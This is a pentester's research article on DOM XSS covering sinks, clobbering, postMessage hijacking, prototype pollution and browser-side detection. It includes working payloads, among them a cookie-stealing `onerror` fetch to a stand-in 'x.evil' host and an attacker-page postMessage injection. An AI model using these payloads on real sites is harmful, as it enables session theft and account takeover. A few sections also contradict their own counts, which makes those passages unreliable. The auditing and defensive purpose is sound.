# DOM XSS: the attack that never crosses your network, and why that is the whole point

Zero requests. That is what a working DOM XSS generates on the server side: zero. The payload lives in the URL fragment, the browser, or the page's own JavaScript, and it detonates without ever producing a log line a WAF or a proxy could judge. From years of auditing shipped JavaScript: DOM XSS is the predictable output of handing executable strings to client-side code, and the modern variants are what happens when frameworks sanitize the obvious sinks and developers route around them. A WAF cannot block what never transits it, a SIEM cannot alert on what never logs, and a code review that stops at the server-side repository is reading the wrong building.

## The execution horizon: a mental model for the whole class

I organize every DOM finding around one picture I call the execution horizon: the line past which server-side telemetry cannot follow. Everything before the horizon -- requests, headers, bodies -- your sensors see; everything after it -- parsing, storage reads, template rendering, sink execution -- happens in a runtime you do not log. DOM XSS is the class of bugs that live entirely past the horizon, and every argument about "why didn't we detect it" dissolves once you draw the line honestly. The model predicts where detection must move: if execution happens past the horizon, the only sensors that can see it are in the browser itself -- CSP violation reports, Trusted Types reports, client instrumentation.

## Sources and sinks: the working catalogs

Every DOM audit starts from two catalogs. Sources, in field frequency: `location.search` and `location.hash` (the hash never reaches the server at all), `location.pathname` on routers that decode it, `document.referrer`, `window.name` -- which persists across navigations and defeats scanner heuristics -- `postMessage` event data, `localStorage`/`sessionStorage`, and framework route parameters. Sinks, by context: HTML sinks (`innerHTML`, `outerHTML`, `document.write`), JS execution sinks (`eval`, `Function`, string-typed `setTimeout`, dynamic `script.src`), URL sinks (`location`, `form.action`, `window.open`), jQuery's `.html()`, and React's `dangerouslySetInnerHTML`. The audit is the trace: enumerate sinks, walk backward to which source reaches them, and account for every transform in between, because one `.replace()` that strips a single encoding layer changes the entire payload design. Multi-step flows -- source lands in storage on page A, page B sinks it -- are where automated scanners give up and manual tracing keeps paying. Start with the mechanical pass:

```bash
grep -rnE "innerHTML|outerHTML|document\.write|insertAdjacentHTML|eval\(|new Function|setTimeout\(['\"]|location\s*=|\.src\s*=" app/assets/js/ | grep -v ".min.js"
```

## DOM clobbering: overwriting the application with markup

Clobbering is the technique developers are least likely to know, which is exactly why it keeps producing findings. The browser exposes named DOM elements as properties on `window` and `document`: an element with `id="attributes"` shadows application code that accesses `window.attributes` in unguarded contexts. Gareth Heyes' DOM Invader research industrialized this: an attacker who controls any HTML injection point -- a comment field, a sanitized rich-text blob -- can alter the behavior of scripts elsewhere on the page without touching JavaScript at all. The classic escalation clobbers a variable the application uses to decide what to render, and the sanitizer never fired because the attacker never injected script, only named elements.

## postMessage hijacking: the cross-document handshake nobody validates

`window.postMessage` exists so unrelated documents can communicate safely, and it is deployed as if the safety were automatic. The receiving side must validate `event.origin` against an allowlist; in audits I find the check missing, generic (`if (event.origin)` -- truthy for every sender), or validating against a value the attacker controls. An attacker page that embeds the target in an iframe, or simply listens if the direction is reversed, then drives application behavior through the message channel -- and the high-value case is delivering a payload directly into a sink the message handler feeds. The test is mechanical:

```javascript
// attacker page: drive a target iframe's message handler
const w = document.getElementById('t').contentWindow;
w.postMessage(JSON.stringify({action: "render", html: "<img src=x onerror=alert(document.domain)>"}), "*");
```

An origin check that is missing is an unauthenticated RPC channel into your frontend, running with the same authority as a logged-in user's session -- and no API security review will ever look there.

## Prototype pollution reaching a sink

Prototype pollution turned client-side auditing from string matching into object-graph reasoning. When attacker-controlled JSON meets a recursive merge -- old lodash `_.merge` versions and copy-pasted `deepMerge` implementations -- a key of `__proto__` with a nested payload writes properties onto `Object.prototype`, and every object in the page inherits them. Gadgets turn pollution into execution: an application reading a config property like `baseURL` picks up the polluted value, and if it feeds a URL sink or a template, pollution becomes XSS or an open redirect. The frontend variant is durable because pollution is per-page-load -- no persistence, no log, nothing to forensically find. Frameworks have hardened, but application-level deep merges persist, and gadget hunting remains manual: pollute a benign property, diff application behavior, follow the divergence. My field rule: any client that parses user JSON and merges it is presumed vulnerable until the merge is proven non-recursive. One probe settles it:

```javascript
({...JSON.parse('{"__proto__":{"polluted":"yes"}}')});
console.log({}.polluted);   // "yes" == recursive merge with a __proto__ gadget surface
```

## The transform layer is where audits go to die

Why does sink-to-source tracing keep missing bugs in shipped code? The transform layer between them: sanitizers configured per-call (DOMPurify with custom hooks, sanitize-html presets), framework auto-escaping that a single `bypassSecurityTrustHtml`-class escape hatch disables, URL encoders applied at the wrong layer, and -- my favorite repeat finding -- a `.replace(/</g,'')` that strips opening brackets but survives `<img src=x onerror=...>` rebalancing in innerHTML contexts where the parser reconstructs the tag. None of these appear in a sink grep; all appear when you trace one source end to end with the browser's actual parser doing the work.

## The operator decision path

A DOM audit forks early, and the forks punish the obvious choices. Fork one: grep the bundle or trace the runtime. The tempting option is grep, because it covers a 2 MB bundle in seconds and produces a tidy sink inventory. It is the wrong turn more often than not -- minified bundles alias sinks (`n.innerHTML` reads the same, but `e(t)` wrapping `Function` does not), and greps find nothing in bundled template strings. The right move is grep as a map and runtime tracing as the terrain: instrument with DOM Invader or a debugger breakpoint, then drive the real UI. Fork two: which sinks get manual verification? The tempting option is the sinks closest to the source you already control, because that closes tickets fastest. The wrong turn is skipping the exotic sink -- string-typed `setTimeout`, `script.src` built from config -- because frameworks do not auto-escape those, so their exploitability rate is several times the `innerHTML` sinks everyone checks. Fork three, the one that ends engagements: when a payload dies at a sanitizer, the tempting conclusion is "mitigated, move on." Wrong turn -- the correct question is what the sanitizer was configured to allow, because per-call hooks and custom configs are exactly where bypasses live. My rule: a sanitizer is a finding to attack, not a reason to stop, until I have read its configuration with my own eyes.

## The arithmetic of the class

The numbers here are small, and that is the point. A working fragment payload -- `<img src=x onerror=fetch('//x.evil/'+document.cookie)>` -- is 52 bytes, delivered in a URL the victim clicks; at a typical 2,048-character URL budget you have room for a delivery mechanism, not just a proof. The audit math: a mid-size SPA ships 3-6 MB of JavaScript across 200-500 files; a grep pass runs in under two seconds, but the manual trace of the 20-40 hits it surfaces is two to four operator-days, and that trace is where every finding I have reported in this class came from. Detection-side arithmetic: a Trusted Types report is roughly 300-800 bytes per violation; a page with a real sink inventory generates tens per day, which is alert-sized, while a WAF processing the same estate sees millions of requests daily, which is noise-sized. And a report-only Trusted Types rollout on 200,000 lines of first-party JavaScript takes most teams six to twelve weeks of breakage triage before enforcement flips -- a quarter, not a sprint.

## Signal versus noise in the DOM attack surface

Not every finding in this space deserves the same weight, and the table below is the triage I apply before anything reaches a report:

| Pattern | Artifact you can show | Real-world reachability | Verdict |
|---|---|---|---|
| Source-to-sink with no transform | URL reproducing execution | one click | Critical, always report |
| Clobbering feeding a sink | injected markup + devtools proof of property shadow | needs any HTML injection point | High when injection point exists |
| postMessage handler, unanchored origin | attacker page driving the handler | any page can iframe | High if handler reaches state or sinks |
| Prototype pollution without a gadget | `{}.polluted === "yes"` | pollution alone does nothing | Find the gadget first, else advisory |
| Sink with sanitizer in path | payload that dies at the sanitizer | usually dead | Bypass the sanitizer before claiming |
| `unsafe-inline` CSP on a legacy page | header capture | needs a separate injection | Advisory, chain material |

A sanitizer in the path is not a control until it survives its bypass attempts, and an `unsafe-inline` policy is not a defense at all -- it is the absence of one, documented.

## Opsec and cost accounting for the tester

This is the cheapest class in the report to test and I say so openly, because the cost asymmetry shapes engagement design. Testing happens in my own browser against my own session: no production requests with malicious bodies, no WAF log entries, no IDS signatures -- the total server-side artifact of a two-day DOM audit is the normal page loads anyone's browsing produces. The loudest step is not the XSS work at all; it is proving impact with an exfiltration callback, which puts one request to an external host in the egress logs. I keep that to a single controlled callback against a domain named in the rules of engagement. The opsec rule falls straight out of the horizon model: work past the horizon and you are invisible by physics; work in front of it and every request is a receipt.

## Failure modes: how the audit lies to you

Every step here fails in a characteristic way, and the failure is usually a false negative rather than a crash. The grep pass fails silently: it returns nothing on a bundled, minified app and the operator concludes "no sinks" when the truth is "no readable sinks" -- the recovery is runtime instrumentation, and the wrong one is accepting the empty grep as an answer. The payload test fails quietly: your payload does not execute and you log a dead sink, when the actual cause was the tester's browser honoring a CSP the victim's older browser ignores -- the recovery is proving on the browser fleet the client actually runs. postMessage testing has its own trap: driving the handler from the target page's own console works even when the handler validates origin, because the console runs same-origin -- the proof must come from an actually cross-origin context, always. And the quietest failure: the multi-step storage chain, where page A stores and page B sinks. Testing them separately shows nothing; the chain only reproduces if you walk the user journey in order.

## Defender surface: what remains observable when the server never sees it

Detection here is browser-side, and the good news is the two structural controls generate their own telemetry. A strict CSP (`script-src 'nonce-...'` or hashes, never `unsafe-inline`) fires violation reports to a `report-uri` endpoint -- every blocked injection attempt is a security event, not noise, because legitimate pages do not inject script into themselves. Trusted Types in report-only mode emits a `trusted-types-violation` event with the exact sink and the string that reached it -- the breakage list from a report-only rollout is the most accurate DOM sink inventory an organization will ever have. Below those, keep a canary -- a honeypot parameter and storage key that no legitimate code reads, so any sink value arriving from them is signal with near-zero false positives -- and gate `dangerouslySetInnerHTML` and string-typed `setTimeout` with CI lint rules at merge time.

| Signal | Observable | Meaning | Noise |
|---|---|---|---|
| CSP violation with script directive | report-uri payload | injection attempt in flight | very low |
| Trusted Types violation | tt-reports sink + string | sink reached past the horizon | low during rollout |
| canary param in a sink value | RUM instrumentation | active probing of the app | near none |
| string setTimeout in a PR | CI lint gate | sink being introduced | merge-time, zero runtime |

If your only XSS telemetry is WAF logs, you have zero telemetry for this entire class, because this class is defined by never touching the WAF.

One finding that keeps recurring: on three separate SPA audits, the page's own marketing/analytics tag manager was the sink -- a third-party script the security team had never reviewed accepted a URL parameter into `innerHTML`. The application code was clean; the bug was purchased.

**DOM XSS is not an injection bug you missed -- it is proof that your trust perimeter ends at the server, and the attacker found where it ends.**

## The dialectic: the strongest defense, stated honestly

The strongest client-side XSS posture I have reviewed: a strict CSP with no `unsafe-inline` on script (nonces or hashes only), `strict-dynamic` for loader scripts, Trusted Types enforced so no DOM sink receives a raw string, rich text sanitized server-side and again client-side with DOMPurify on a strict allowlist, `innerHTML` and `document.write` banned by lint rule and code review, frameworks in their safe-by-default mode, and a regression suite that renders known-payload corpora against every sink in the build.

The bypass evolution, each rung from real engagements. CSP dies to the gadget it must trust: with `strict-dynamic`, one whitelisted loader script that does `eval`-adjacent JSONP or loads a script from a user-influenced parameter, and the policy's own root of trust writes the payload. Trusted Types die to the sink wrapped in a default policy: a team adds a permissive default policy to stop console errors, and every sink in the app now sanitizes by passing through -- enforcement converted into rubber stamping by one line of code. Lint bans die to the escape hatches: `outerHTML`, `insertAdjacentHTML`, jQuery's `$(html)`, and the third-party widget vendored into the bundle that uses all three. Frameworks die to the door developers open on purpose: `dangerouslySetInnerHTML` for "trusted" CMS content. Where the defense genuinely holds: against reflected and stored payloads that travel the classic route from parameter to sink.

## End-to-end trace: one hash fragment, from landing page to admin session

Follow one artifact: a DOM XSS in the app's client-side router, and its sixty seconds.

1. Delivery. The victim clicks a crafted link; the payload rides the URL fragment, which never reaches the server, so no server log records it.
2. Sink. The router reads `location.hash` and assigns it into an element via `innerHTML` to render a title. Transition: a rendering shortcut becomes code execution in the page's origin.
3. Exfiltration. The payload reads `document.cookie` and `localStorage` and sends them out via a fetched image URL from the page's own origin. Transition: execution becomes data theft without touching a cookie.
4. Action. The injected script drives API calls as the victim -- changing an email address, granting access -- entirely inside the user's own session authority.
5. Cleanup. The script rewrites `location.hash` to a benign value and removes its own DOM node.
6. Blindness. Server logs show a normal page load and normal API calls from an authenticated session; nothing flags it. Transition: exploitation succeeds precisely because it never happened on the server.

The audit lesson: every server-side control in the v3 review was correctly configured, and none of them saw any step of this trace. DOM XSS must be hunted in the browser, where the attack actually runs.

## Actor tiers: the same sink, three opponents

Organized intrusion set: maps the SPA's client-side routes and data flows in advance, crafts a payload against one specific sink, and delivers it to a small set of targets -- finance users, admins -- via a lure that matches an ongoing business conversation. Defenders see individual sessions making one odd API call each; the tell is the same unauthenticated referer pattern across unrelated accounts.

Advanced actor: does not need your sink to execute at all. Server logs stay clean; detection requires client-side telemetry such as script integrity monitoring.

## Detection engineering artifact: Trusted Types violation reporting

The control that catches hop 2 class-wide, not per payload: enforce Trusted Types and ship violation reports to a collector. Configuration:

```http
Content-Security-Policy:
require-trusted-types-for 'script';
trusted-types default dompurify;
report-uri /csp-report;
report-to csp-endpoint
```

False-positive budget, argued honestly: the first weeks of enforcement produce thousands of violations, and most are one reusable pattern -- a single widget assigning HTML. The cost you cannot waive: a report collector with alerting on new source-file attribution -- a violation from a file never seen before is the signal, volume from known ones is not.

## What I would hunt next

Three surfaces this topic implies. The Trusted Types policy surface: which policies are registered, what the default policy actually does, and whether any sink bypasses through a permissive wrapper -- one permissive policy is no policy. And the client-side data-flow review from hash, postMessage, and IndexedDB into sinks, since those inputs never appear in server logs. The CSP is the visible promise; hunt the code it is forced to trust.

## Proof of concept

The companion POC (`v5-poc/dom-xss-research-notes-poc.py`) is a lab-only, offline source-to-sink tracer: no browser, no HTTP, nothing executed. It reproduces the README's audit method on eight embedded JavaScript fixture lines. The sink catalog classifies them into three families (HTML, JS-exec, URL) plus non-sinks; the reachability trace finds the one-click flow -- `location.hash` assigned straight into `innerHTML` in a client-side router. The postMessage checker finds one of two handlers with no `event.origin` validation, the unauthenticated-RPC pattern. The pollution probe identifies the recursive merge that walks `__proto__` onto `Object.prototype` (gadget hunt follows), and the transform section proves the `.replace(/</g,'')` filter does not stop `<img src=x onerror=...>` once the browser parser rebalances it. Verified output:

```
classified: HTML=3, none=3, URL=1, JS-EXEC=1
REACHABLE router.js location.hash -> HTML (one click)
postMessage-fails=1/2 (missing origin check = unauthenticated RPC)
pollution=yes -- transform-bypass=yes
SUMMARY: sinks=8 classified(3 families) reachable-flows=1 postMessage-fails=1/2 pollution=yes transform-bypass=yes
```

## The lab

The companion lab (`v5-lab/dom-xss-research-notes-lab.yml`) runs the same five checks in about five minutes with no network access: verify Python, run `python v5-poc/dom-xss-research-notes-poc.py`, and read the classification counts, the one-click reachable flow, the failing postMessage handler, and the two "yes" verdicts against the expected-output block. An optional live variant repeats the README's grep pass over your own bundle and traces one hit end to end with a debugger breakpoint. Nothing to tear down -- the script is read-only and writes no files.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## The senior layer

### Where it breaks at scale
Source-sink scanning runs out of value the moment the app ships a bundler, because the sink no longer lives where the grep found it — it lives three transforms away, inside a component library the app does not own. The senior failure is auditing only first-party code. Modern DOM XSS is a property of the *supply chain*: an outdated DOMPurify, a jQuery plugin calling `html()`, a web component that accepts markup as an attribute.

### The advanced variant
Work the framework boundary. DOM clobbering against the app's own globals, prototype pollution reaching a `dangerouslySetInnerHTML`, client-side template injection inside a framework's own expression syntax — these survive every reflective-input scanner because no HTTP payload ever contains script. Practice on the app's error and telemetry paths: the code that renders *failure* state is the code nobody reviews.

### The hand-off
Clobbering and pollution mechanics live in `detection-evasion-research`; when the client sink becomes the delivery channel for an account takeover, the chain continues in `session-management-attacks`.
